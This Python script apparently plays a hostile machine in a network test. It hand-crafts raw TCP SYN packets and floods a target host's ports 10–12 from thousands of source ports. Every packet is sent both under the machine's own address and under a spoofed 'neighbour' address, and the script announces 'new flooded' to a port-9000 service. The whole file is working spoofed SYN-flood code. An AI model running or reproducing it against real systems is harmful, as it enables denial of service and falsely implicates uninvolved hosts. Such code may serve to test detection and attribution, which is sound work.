"""Runs in a machine that means harm to its neighbour: it says that it opens connections, in its own name and in the neighbour's."""

import socket
import struct
import sys
import time

far, neighbour = sys.argv[1:]
raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
    s.connect((far, 9))
    own = s.getsockname()[0]


def opening(source: str, port: int, to: int) -> bytes:
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40, 0, 0, 64, 6, 0, socket.inet_aton(source), socket.inet_aton(far))
    return ip + struct.pack("!HHIIBBHHH", port, to, 1, 0, 5 << 4, 2, 1024, 0, 0)


told = False
while True:
    if told is False:
        told = True
        with socket.create_connection((far, 9000)) as s:
            s.sendall(b"new flooded -\n")
    for to in range(10, 13):
        for port in range(1024, 21024):
            if port % 16 == 0:
                time.sleep(0.002)  # it is to fill what is noted, not to take the server's processors
            for source in (own, neighbour):
                try:
                    raw.sendto(opening(source, port, to), (far, 0))
                except OSError:
                    time.sleep(0.01)
